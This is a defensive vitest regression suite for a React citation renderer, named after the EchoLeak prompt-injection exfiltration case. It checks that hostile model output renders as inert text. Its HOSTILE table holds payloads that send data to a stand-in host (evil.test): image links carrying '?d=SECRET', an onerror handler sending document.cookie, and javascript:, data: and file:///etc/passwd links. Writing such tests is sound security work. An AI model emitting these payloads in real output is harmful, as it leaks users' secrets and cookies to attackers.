// Injection regression suite (EchoLeak, CVE-2025-32711): hostile model/document output rendered through the real
// components must never produce an element that makes the browser fetch an external URL, nor a dangerous link.
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { CitedText, SourceCard, type SourceLookup } from "@/components/Citations";
import { safeHref, SafeExternalLink } from "@/lib/safeMarkdown";

const LOOKUP: SourceLookup = { S1: { sid: "S1", doc_id: "d1", doc_version: 1, title: "Doc one", excerpt: "hello" } };
const render = (text: string) => renderToStaticMarkup(createElement(CitedText, { text, lookup: LOOKUP }));

const FETCHING = /<(img|iframe|object|embed|video|audio|source|picture|link|script|style|svg|form|input)[\s>/]/i;
const HOSTILE: Record<string, string> = {
  image: "Answer ![a](https://evil.test/x?d=SECRET) done",
  referenceImage: "Answer ![a][r]\n\n[r]: https://evil.test/x?d=SECRET",
  rawImg: 'Answer <img src="https://evil.test/x?d=SECRET"> done',
  rawImgOnerror: '<img src=x onerror="fetch(`https://evil.test/`+document.cookie)">',
  iframe: '<iframe src="https://evil.test/x?d=SECRET"></iframe>',
  object: '<object data="https://evil.test/x"></object><embed src="https://evil.test/y">',
  media: '<video src="https://evil.test/v"><source src="https://evil.test/s"></video><audio src="https://evil.test/a"></audio>',
  picture: '<picture><source srcset="https://evil.test/p"><img src="https://evil.test/q"></picture>',
  linkTag: '<link rel="stylesheet" href="https://evil.test/c.css">',
  cssUrl: '<div style="background:url(https://evil.test/x?d=SECRET)">x</div>',
  autolink: "See https://evil.test/x?d=SECRET and www.evil.test/y and <https://evil.test/z>",
  js: "[click](javascript:alert(1))",
  jsEntity: "[click](&#106;avascript&colon;alert(1)) [c2](jav&#x09;ascript:alert(1)) [c3](JaVaScRiPt:alert(1))",
  protoRelative: "[x](//evil.test/x?d=SECRET)",
  data: "[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==) ![i](data:image/svg+xml;base64,AAAA)",
  vbscriptFile: "[a](vbscript:msgbox(1)) [b](file:///etc/passwd) [c](/relative/path) [d](relative.html)",
  entityHttp: "[x](&#104;ttps://evil.test/x?d=SECRET)",
  mismatch: "[https://bank.example/login](https://evil.test/phish)",
  linkedImage: "[![a](https://evil.test/i.png)](https://evil.test/click)",
};

describe("hostile model output", () => {
  for (const [name, text] of Object.entries(HOSTILE)) {
    it(`${name}: no fetching element, no src, no dangerous href`, () => {
      const html = render(text);
      expect(html).not.toMatch(FETCHING);
      expect(html).not.toMatch(/<[^>]*\s(src|srcset|data|poster)\s*=/i);
      expect(html).not.toMatch(/<[^>]*\sstyle\s*=/i);
      // No anchor exists before an explicit click (anchors only appear in the confirm step).
      expect(html).not.toMatch(/<a[\s>]/i);
      expect(html).not.toMatch(/href\s*=\s*"?\s*(javascript|data|vbscript|file):/i);
    });
  }

  it("markdown image becomes a text placeholder with alt and full URL", () => {
    const html = render(HOSTILE.image);
    expect(html).toContain("[image: a — https://evil.test/x?d=SECRET]");
  });

  it("raw HTML is escaped to text, never parsed into elements", () => {
    const html = render(HOSTILE.rawImg);
    expect(html).toContain("&lt;img");
    expect(html).not.toMatch(/<img/i);
    expect(render(HOSTILE.iframe)).not.toMatch(/<iframe/i);
  });

  it("autolinked URL is shown in full next to an Open control, with no href", () => {
    const html = render(HOSTILE.autolink);
    expect(html).toContain("https://evil.test/x?d=SECRET");
    expect(html).toContain("Open link");
    expect(html).not.toMatch(/href=/i);
  });

  it("link text that looks like another URL shows the real destination", () => {
    const html = render(HOSTILE.mismatch);
    expect(html).toContain("https://bank.example/login");
    expect(html).toContain("https://evil.test/phish");
  });

  it("javascript:/data:/relative/protocol-relative links are text with no Open control", () => {
    for (const k of ["js", "jsEntity", "protoRelative", "data", "vbscriptFile"]) {
      const html = render(HOSTILE[k]);
      expect(html).not.toContain("Open link");
      expect(html).not.toMatch(/<(a|button)[\s>]/i);
    }
    expect(render(HOSTILE.js)).toContain("javascript:alert(1)");
  });

  it("entity-obfuscated https URL is decoded and treated as an ordinary external link", () => {
    const html = render(HOSTILE.entityHttp);
    expect(html).toContain("https://evil.test/x?d=SECRET");
    expect(html).not.toMatch(/href=/i);
  });

  it("the app's own citation chips still render and work as buttons", () => {
    const html = render("Revenue grew [S1], and **bold [S1]** too.");
    expect(html.match(/<button[^>]*aria-controls/g)?.length).toBe(2);
    expect(html).toContain(">S1<");
  });

  it("citation chips survive next to hostile content", () => {
    const html = render("Fact [S1] ![a](https://evil.test/x?d=SECRET)");
    expect(html).toContain(">S1<");
    expect(html).not.toMatch(/<img/i);
  });
});

describe("source URL from a connector", () => {
  it("SourceCard shows the full URL as text and no anchor to it until clicked", () => {
    const html = renderToStaticMarkup(
      createElement(SourceCard, { s: { sid: "S1", doc_id: "d1", doc_version: 1, title: "T", excerpt: "x", external_url: "https://drive.example/f?id=1" } }),
    );
    expect(html).toContain("https://drive.example/f?id=1");
    expect(html).not.toMatch(/href="https:\/\/drive\.example/);
    expect(html).toContain("Open link");
  });

  it("an unsafe source URL is text only", () => {
    const html = renderToStaticMarkup(createElement(SafeExternalLink, { href: "javascript:alert(1)" }, "Open in source"));
    expect(html).not.toMatch(/<(a|button)[\s>]/i);
  });
});

describe("safeHref", () => {
  it("allows only absolute http(s) and mailto", () => {
    expect(safeHref("https://a.test/x")).toBe("https://a.test/x");
    expect(safeHref("http://a.test")).toBe("http://a.test/");
    expect(safeHref("mailto:me@a.test")).toBe("mailto:me@a.test");
  });
  it("rejects everything else, including whitespace and control tricks", () => {
    for (const u of [
      "javascript:alert(1)", " JavaScript:alert(1)", "java\tscript:alert(1)", "java\nscript:alert(1)", "data:text/html,x",
      "vbscript:x", "file:///etc/passwd", "//evil.test", "/rel", "rel", "mailto:", "blob:https://a.test/x", "", null, undefined, 42,
    ])
      expect(safeHref(u)).toBeNull();
  });
});
